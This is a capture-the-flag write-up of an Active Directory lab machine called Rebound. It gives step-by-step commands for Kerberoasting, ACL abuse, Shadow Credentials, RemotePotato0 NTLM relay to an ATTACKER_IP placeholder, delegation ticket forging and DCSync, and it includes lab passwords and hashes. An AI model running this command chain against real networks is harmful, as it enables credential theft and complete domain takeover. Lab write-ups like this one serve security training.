+++
date = '2026-11-26T12:43:42+01:00'
draft = false
title = 'Rebound Writeup EN'
+++
**Author**: **`joy.scd01`**

**Date**: **`25/11/2026`**

![pwn.png](/images/imgs_rebound/pwn.png)

---
# Introduction

_**Rebound**_ is an **Insane-rated Active Directory** environment, though I'd say the rating is front-loaded onto the very end. Everything up to the last stretch (the **RID brute force**, **Kerberoasting**, **nested group ACL abuse**, the **session-hijacking** primitive) was involved but never genuinely hard; each step had a clear enough signal pointing to the next one. The real brainfuck is the final part, where a deliberately broken constrained delegation setup forces you to build a forwardable ticket out of pieces that, individually, were never meant to produce one.

The initial foothold comes from enumerating users over SMB with a null session, cracking a Kerberoastable service account, and riding a chain of group memberships into a **Shadow Credentials attack** to get a WinRM-capable account. From there, the path to root requires spotting a logged-on user through a local-vs-remote session quirk, abusing a **cross-session NTLM relay** technique to capture that user's credentials, reading a **GMSA password**, and finally combining **Resource-Based Constrained Delegation** (**RBCD**) with a constrained-delegation-without-protocol-transition target to forge a forwardable ticket and **DCSync** the domain.

---
# Techniques Used

- **RID Brute Force**
- **Password Spraying (credential reuse)**
- **AS-REP Roasting**
- **Kerberoasting**
- **BloodHound AD Mapping**
- **ACL Abuse (AddSelf / GenericAll over nested groups and OUs)**
- **Shadow Credentials Attack (Certipy)**
- **Local vs. Remote Session Enumeration (RunasCs)**
- **Cross-Session NTLM Relay (RemotePotato0)**
- **GMSA Password Extraction**
- **Resource-Based Constrained Delegation (RBCD) Abuse**
- **Constrained Delegation Without Protocol Transition Abuse (S4U2Self / S4U2Proxy)**
- **DCSync**

---
# Enumeration

## nmap

Initial full TCP port scan:

```bash
nmap -p- rebound -Pn
```

```text
PORT      STATE SERVICE
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
5985/tcp  open  wsman
9389/tcp  open  adws
47001/tcp open  winrm
```

Targeted scan with scripts and service detection:

```bash
nmap -sC -sV rebound -Pn
```

```text
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-11-24 16:36:59Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: rebound.htb, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: rebound.htb, Site: Default-First-Site-Name)
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: rebound.htb, Site: Default-First-Site-Name)
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: rebound.htb, Site: Default-First-Site-Name)
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```

I added `rebound.htb` and `dc01.rebound.htb` to `/etc/hosts`.

## SMB Enumeration

I started with unauthenticated/Guest checks:

```bash
nxc smb rebound.htb -u 'Guest' -p '' --shares
```

![smb1.png](/images/imgs_rebound/smb1.png)

```bash
smbclient \\\\rebound.htb\\Shared -U 'Guest'
```

![smb2.png](/images/imgs_rebound/smb2.png)

Nothing of interest inside the **`Shared`** share.

```bash
nxc smb rebound.htb -u 'Guest' -p '' --users
```

![smb3.png](/images/imgs_rebound/smb3.png)

No results, user enumeration was not giving me anything, so I moved to a **RID brute force** instead:

```bash
nxc smb rebound.htb -u Guest -p '' --rid-brute
```

![rid-brute1.png](/images/imgs_rebound/rid-brute1.png)

**Note**: _Here I made a mistake that cost me a lot of time. I initially assumed the users returned by this first brute force were the only ones on the domain, and spent a while stuck without any way to progress. Going back over my steps, I realized the default brute force range stops at a RID below 3382, and the interesting accounts were sitting above that._

![rid-brute2.png](/images/imgs_rebound/rid-brute2.png)

Re-running with a higher upper bound fixed it:

```bash
nxc smb rebound.htb -u 'Guest' -p '' --rid-brute 10000
```

![rid-brute3.png](/images/imgs_rebound/rid-brute3.png)

After cleaning the output, I had a usable list of domain users:

```text
Administrator
Guest
krbtgt
ppaul
llune
fflock
jjones
mmalone
nnoon
ldap_monitor
winrm_svc
batch_runner
tbrady
```

I tried a **password spray** assuming **`username:username` reuse**:

```bash
nxc smb rebound.htb -u users.txt -p users.txt --continue-on-success
```

![spray_fail.png](/images/imgs_rebound/spray_fail.png)

No hits, so I moved to **Kerberos**-based attacks.

---
# Initial Foothold | Kerberos Attacks & BloodHound Mapping

I first tried **AS-REP Roasting** against the userlist:

```bash
nxc ldap rebound.htb -u users.txt -p '' --asreproast asreproast.txt
```

![as-rep.png](/images/imgs_rebound/as-rep.png)

This returned a hash for **`jjones`**:

```bash
hashcat jjones.hash /usr/share/wordlists/rockyou.txt
```

It didn't crack against **`rockyou.txt`**, so I moved on to **Kerberoasting**. Since **`jjones`** doesn't require pre-authentication, I could request service tickets for the whole userlist without needing valid credentials:

```bash
GetUserSPNs.py -no-preauth jjones -usersfile users.txt -dc-host <DC_IP> rebound.htb
```

![roast.png](/images/imgs_rebound/roast.png)

This returned four **TGS tickets**: for **`krbtgt`**, **`DC01$`**, **`ldap_monitor`**, and **`delegator$`**. The names **`ldap_monitor`** and **`delegator`** immediately stood out, so I prioritized cracking those first:

```bash
hashcat ldap.hash /usr/share/wordlists/rockyou.txt
```

![cracked.png](/images/imgs_rebound/cracked.png)

That cracked, giving me a plaintext password for **`ldap_monitor`**: **`1GR8t@$$4u`**.

```bash
nxc smb rebound.htb -u 'ldap_monitor' -p '1GR8t@$$4u'
```

![validate.png](/images/imgs_rebound/validate.png)

Credentials confirmed. I then re-**sprayed** the userlist with this password, in case it was reused elsewhere:

```bash
nxc smb rebound.htb -u users.txt -p '1GR8t@$$4u' --continue-on-success
```

![spray.png](/images/imgs_rebound/spray.png)

Hit on user **`oorend`**:

```bash
nxc smb rebound.htb -u 'oorend' -p '1GR8t@$$4u'
```

![no-remote.png](/images/imgs_rebound/no-remote.png)

No remote access with this account, though. With two working sets of credentials and no obvious shell, it was time to map the domain properly:

```bash
bloodhound-python -u ldap_monitor -p '1GR8t@$$4u' -ns 10.129.232.31 -d rebound.htb -c all --zip
```

![harvest.png](/images/imgs_rebound/harvest.png)

---
# Initial Access | Two Paths via Nested Group Abuse

**BloodHound** showed a short but effective ACL path from **`oorend`**:

![hound2.png](/images/imgs_rebound/hound2.png)

- **`oorend`** has **`AddSelf`** on the group **`SERVICEMGTM`**
- **`SERVICEMGTM`** has **`GenericAll`** on the OU **`SERVICE USERS`**
- The **`SERVICE USERS`** OU contains the **`winrm_svc`** account

To interact with **Kerberos** cleanly for the rest of the box, I generated a local **`krb5.conf`**:

```bash
nxc smb dc01.rebound.htb --generate-krb5-file rebound.krb5
export KRB5_CONFIG=rebound.krb5
sudo cp rebound.krb5 /etc/krb5.conf
```

![krb5.png](/images/imgs_rebound/krb5.png)

I first tried adding **`oorend`** to **`SERVICEMGTM`** using **`pth-net`** as described in the **BloodHound** guide:

```bash
pth-net rpc group addmem "SERVICEMGTM" oorend -U "rebound.htb/oorend%1GR8t@$$4u" -S rebound.htb
```

This failed, so I switched to **BloodyAD**, which handled it correctly:

```bash
bloodyad -d rebound.htb -u oorend -p '1GR8t@$$4u' --host dc01.rebound.htb add groupMember ServiceMgmt oorend
```

![addmem.png](/images/imgs_rebound/addmem.png)

With **`oorend`** now a member of **`SERVICEMGTM`**, the inherited **`GenericAll`** let me grant myself full control over the **`SERVICE USERS`** OU:

```bash
bloodyad -d rebound.htb -u oorend -p '1GR8t@$$4u' --host dc01.rebound.htb add genericAll 'OU=SERVICE USERS,DC=REBOUND,DC=HTB' oorend
```

![genericall.png](/images/imgs_rebound/genericall.png)

From here there were two ways to take over **`winrm_svc`**.

**`1.`** **The easy way** (I avoided this one: resetting a service account's password is noisy and not something I want to default to while preparing for CRTO):

```bash
bloodyad -d rebound.htb -u oorend -p '1GR8t@$$4u' --host dc01.rebound.htb set password winrm_svc 'Stars0%'
evil-winrm -i rebound.htb -u winrm_svc -p 'Stars0%'
```

**`2.`** **The OPSEC-friendly way**: abusing the **`GenericAll`** to add **Shadow Credentials** to **`winrm_svc`** instead of touching its password, via **Certipy**:

```bash
certipy-ad shadow auto -username oorend@rebound.htb -password '1GR8t@$$4u' -k -account winrm_svc -target dc01.rebound.htb
```

![winrm_svc_hash.png](/images/imgs_rebound/winrm_svc_hash.png)

This returns an **NT hash** for **`winrm_svc`** without ever changing its real password:

```bash
evil-winrm -i rebound.htb -u winrm_svc -H 4469650fd892e98933b4536d2e86e512
```

```bash
type C:\Users\winrm_svc\Desktop\user.txt
```

![userf.png](/images/imgs_rebound/userf.png)

**User flag obtained.**

---
# Lateral Movement | Session Hijacking & Cross-Session NTLM Relay

With a shell as **`winrm_svc`**, I checked who else had a profile on the box

![user.png](/images/imgs_rebound/user.png)

Back in **BloodHound**, I confirmed **`tbrady`** is a real, interesting target: it holds **`ReadGMSAPassword`** over the **`delegator` GMSA account**. 

![readgmsa.png](/images/imgs_rebound/readgmsa.png)

The challenge now was finding a way to actually become **`tbrady`**.

While poking around the filesystem, several session-related commands I tried from the WinRM shell failed outright. 

![session_error.png](/images/imgs_rebound/session_error.png)

The reason is that a WinRM session is a **network logon**, and several session-enumeration APIs (**`tasklist`**, **`query user`**, etc.) refuse to return useful information over a network logon session. The fix is to spawn a new process under a logon type that Windows treats as local, which is exactly what **RunasCs** lets you do:

- https://github.com/antonioCoco/RunasCs

```powershell
cd C:\Users\<username>\AppData\Local\
upload RunasCs.exe
.\RunasCs.exe x x tasklist -l 9
```

![tasklist.png](/images/imgs_rebound/tasklist.png)

With a local-equivalent session, the session IDs became visible, and I noticed one set to **`1`**, meaning an interactive user was logged in. I confirmed it:

```powershell
.\RunasCs.exe x x "query user" -l 9
```

![active_session.png](/images/imgs_rebound/active_session.png)

This pointed to **`tbrady`** being actively logged into the box.

## Cross-Session Attack

I needed a way to capture or relay that interactive session's credentials from my own, lower-privileged WinRM session. Googling around led me to a technique I hadn't used before, the **"Cross Session Attack"**, described here:

- https://www.safebreach.com/blog/remotepotato0-a-complex-active-directory-attack/

**Note**: _In short, this abuses **DCOM/OXID** resolution: by triggering a **DCOM** activation from the box, you can force whichever session is currently interactively logged in (not your own remote session) to make an outbound **NTLM** authentication attempt toward an attacker-controlled endpoint. Since the authentication comes from the victim's own interactive session rather than yours, you can capture or relay the credentials of a user who is logged in locally, even though your own foothold is a plain, low-privileged remote session with no way to touch that user directly._

**RemotePotato0**:
- https://github.com/antonioCoco/RemotePotato0

```powershell
upload RemotePotato0.exe
```

```bash
sudo socat -v TCP-LISTEN:135,fork,reuseaddr TCP:<ATTACKER_IP>:22667
```

```powershell
.\RemotePotato0.exe -m 2 -s 1 -x <ATTACKER_IP> -p 22667
```

![cross-session-attack.png](/images/imgs_rebound/cross-session-attack.png)

This captured an **NTLMv2 hash** for **`tbrady`**:

```bash
hashcat tbrady.hash /usr/share/wordlists/rockyou.txt
```

![cracked2.png](/images/imgs_rebound/cracked2.png)

With valid credentials for an account holding **`ReadGMSAPassword`**, I pulled the **GMSA**'s **NTLM hash** directly:

```bash
nxc ldap rebound.htb -u tbrady -p <tbrady_password> --gmsa -k
```

![gmsapass.png](/images/imgs_rebound/gmsapass.png)

This returned the **NTLM hash** for **`delegator$`**.

---
# Privilege Escalation | Constrained Delegation Abuse

This is where things got genuinely complex. The name **`delegator$`** was a strong hint, and **BloodHound** confirmed it:

- **SPN**: **`browser/dc01.rebound.htb`**

![hound4.png](/images/imgs_rebound/hound4.png)

- **`AllowedToDelegate`: `http/dc01.rebound.htb`**
- **No unconstrained delegation**

![hound3.png](/images/imgs_rebound/hound3.png)

So **`delegator$`** has **constrained delegation**, limited to **`http/dc01.rebound.htb`**. I immediately tried the obvious route, impersonating **`Administrator`**:

```bash
getST.py -spn http/dc01.rebound.htb -impersonate administrator 'rebound.htb/delegator$' -hashes :<delegator_hash>
```

![rbcd_error.png](/images/imgs_rebound/rbcd_error.png)

The request failed at the **S4U2Proxy** stage; inspecting the intermediate **`-self`** ticket confirmed it was missing the forwardable flag, meaning **`delegator$`** is configured without protocol transition. On top of that, **`Administrator`** has the **`NOT_DELEGATED`** flag set, making it a dead end for delegation regardless.

![false_ticket.png](/images/imgs_rebound/false_ticket.png)

This distinction (without protocol transition) matters a lot:

- Without protocol transition, **`delegator$`** can still run **S4U2Self** to get a **service ticket** to itself on behalf of another user.
- But that self-ticket is not forwardable.
- **S4U2Proxy** requires a forwardable ticket as input to request a ticket to the final SPN (**`http/dc01.rebound.htb`**)
- Without a forwardable ticket, the KDC rejects the **S4U2Proxy** request with **`KDC_ERR_BADOPTION`**

What I actually needed was a forwardable ticket for a machine account, obtained through some other path, that I could then feed into **`delegator$`**'s constrained delegation. **RBCD** was the way to get one: by giving a service-ticket-capable account (**`ldap_monitor`**, which already holds Kerberoastable credentials I control) the right to **act on behalf of other identities** to **`delegator$`**, I could use **`ldap_monitor`** as the source of a forwardable ticket.

```bash
rbcd.py 'rebound.htb/delegator$' -hashes :d2aa7d18a9385acf5397ac89b3826b42 -k -delegate-from ldap_monitor -delegate-to 'delegator$' -action write -dc-ip dc01.rebound.htb -use-ldaps
```

With **`msDS-AllowedToActOnBehalfOfOtherIdentity`** on **`delegator$`** now pointing at **`ldap_monitor`**, **`ldap_monitor`** can request forwardable **S4U2Proxy** tickets to any SPN hosted by **`delegator$`**, including **`browser/dc01.rebound.htb`**, **`delegator$`**'s own SPN. Since **`Administrator`** can't be used as the impersonated identity (not delegated), I impersonated **`DC01$`** instead:

```bash
getST.py 'rebound.htb/ldap_monitor:1GR8t@$$4u' -spn browser/dc01.rebound.htb -impersonate DC01$
```

![dc01ticket.png](/images/imgs_rebound/dc01ticket.png)

With a forwardable ticket to **`browser/dc01.rebound.htb`** in hand, I could now feed it as the evidence ticket for **`delegator$`**'s own (non-protocol-transition) constrained delegation to its allowed target, **`http/dc01.rebound.htb`**:

```bash
getST.py -spn 'http/dc01.rebound.htb' -impersonate 'DC01$' 'rebound.htb/delegator$' -hashes :<delegator_hash> -additional-ticket 'DC01$@browser_dc01.rebound.htb@REBOUND.HTB.ccache'
```

![true-ticket.png](/images/imgs_rebound/true-ticket.png)

This finally gave me a usable ticket impersonating **`DC01$`** for **`http/dc01.rebound.htb`**:

```bash
export KRB5CCNAME='DC01$@http_dc01.rebound.htb@REBOUND.HTB.ccache'
```

From here, a **DCSync** impersonating the DC itself was straightforward:

```bash
secretsdump.py -k -no-pass -just-dc-ntlm dc01.rebound.htb
```

![dcsync.png](/images/imgs_rebound/dcsync.png)

This dumped the **Administrator NTLM hash**:

```bash
evil-winrm -i rebound.htb -H <administrator_hash>
```

```bash
type C:\Users\Administrator\Desktop\root.txt
```

![rootf.png](/images/imgs_rebound/rootf.png)

**Root flag obtained.**

---
# Final Thoughts

**_Rebound_** earns its **Insane** rating almost entirely in its last act. Up to that point none of it felt particularly hard to me (**RID brute forcing**, **Kerberoasting**, **nested group ACL abuse**, **GMSA reads** are all things I've done plenty of times on other boxes), and each one had a signal pointing straight to the next. The delegation chain at the end is a different animal: no single primitive in it is exotic, but recognizing exactly which combination gets you past a restriction that was clearly put there to block the obvious path (no protocol transition, NOT_DELEGATED on Administrator) is where the box actually fights back.

The **cross-session NTLM relay** via **RemotePotato0** was the highlight for me, a technique I hadn't used in a live box before, and a good reminder that a "just a low-priv shell" foothold can still have teeth if another user happens to be logged in interactively.

**Sources**:

- **RemotePotato0 (Cross Session Attack) | https://www.safebreach.com/blog/remotepotato0-a-complex-active-directory-attack/**
- **RemotePotato0 | https://github.com/antonioCoco/RemotePotato0**
- **RunasCs.exe | https://github.com/antonioCoco/RunasCs**

---

![badge.jpeg](/images/imgs_rebound/badge.jpeg)